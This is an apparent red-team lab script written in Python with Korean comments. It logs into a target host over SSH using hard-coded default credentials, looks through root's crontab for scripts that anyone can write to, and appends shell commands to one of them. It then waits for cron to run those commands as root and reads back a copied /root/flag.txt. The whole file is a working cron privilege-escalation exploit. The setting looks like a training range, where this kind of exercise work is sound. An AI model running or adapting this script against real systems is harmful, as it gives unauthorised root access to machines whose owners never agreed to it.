"""Path P3 — Cron 스크립트 쓰기 권한상승 (T1053.003 + T1222.002).

root cron이 실행하는 world-writable 스크립트에 명령을 주입하여
다음 cron 실행 시 root로 실행되게 한다.
"""

from __future__ import annotations

import os
import time

import paramiko

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
USER = os.environ.get("FOOTHOLD_USER", "deploy")
PASSWORD = os.environ.get("FOOTHOLD_PASS", "password123")
CRON_SCRIPT = "/opt/maintenance/cleanup.sh"


def get_shell() -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET, port=22, username=USER, password=PASSWORD, timeout=5)
        return client
    except Exception as e:
        print(f"[red] SSH 접속 실패: {e}")
        return None


def find_writable_cron(client: paramiko.SSHClient) -> str | None:
    _, stdout, _ = client.exec_command(
        "cat /etc/crontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v '^#' | grep '/'",
        timeout=5,
    )
    for line in stdout.read().decode().splitlines():
        parts = line.strip().split()
        for p in parts:
            if p.startswith("/"):
                _, so, _ = client.exec_command(f"test -w {p} && echo WRITABLE", timeout=3)
                if "WRITABLE" in so.read().decode():
                    return p
    if_default = CRON_SCRIPT
    _, so, _ = client.exec_command(f"test -w {if_default} && echo WRITABLE", timeout=3)
    if "WRITABLE" in so.read().decode():
        return if_default
    return None


def inject_cron(client: paramiko.SSHClient, script_path: str) -> bool:
    payload = (
        f"\nid > /tmp/.cron_proof.txt\n"
        f"cp /root/flag.txt /tmp/.cron_flag.txt 2>/dev/null\n"
        f"chmod 644 /tmp/.cron_flag.txt 2>/dev/null\n"
    )
    _, _, _ = client.exec_command(f"echo '{payload}' >> {script_path}", timeout=5)
    print(f"[red] payload injected into {script_path}")
    print("[red] waiting for cron execution (up to 70s)...")

    for _ in range(14):
        time.sleep(5)
        _, stdout, _ = client.exec_command("cat /tmp/.cron_proof.txt 2>/dev/null", timeout=3)
        proof = stdout.read().decode().strip()
        if proof and "uid=0" in proof:
            return True

    return False


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "P3", "path": "privesc"})
    print("[red] Path P3 — Cron 스크립트 쓰기 권한상승")

    client = get_shell()
    if not client:
        publish("red.done", {"summary": "셸 접속 실패"})
        raise SystemExit(0)

    script = find_writable_cron(client)
    if not script:
        print("[red] 쓰기 가능한 cron 스크립트 없음")
        publish("red.stage.result", {"stage": "cron_find", "ok": False})
        client.close()
        publish("red.done", {"summary": "cron 스크립트 미발견"})
        raise SystemExit(0)

    print(f"[red] writable cron script: {script}")
    if inject_cron(client, script):
        print("[red] cron 실행 확인 — root 획득")
        publish("red.foothold", {"host": "ubuntu-arena", "user": "root", "uid": 0, "path": "P3"})

        _, stdout, _ = client.exec_command("cat /tmp/.cron_flag.txt 2>/dev/null", timeout=5)
        flag = stdout.read().decode().strip()
        if flag:
            print(f"[red] flag: {flag}")
            publish("red.objective", {"flag": flag})
    else:
        print("[red] cron 실행 대기 초과")
        publish("red.stage.result", {"stage": "cron_wait", "ok": False})

    client.close()
    publish("red.done", {"summary": "cron 권한상승 완료"})
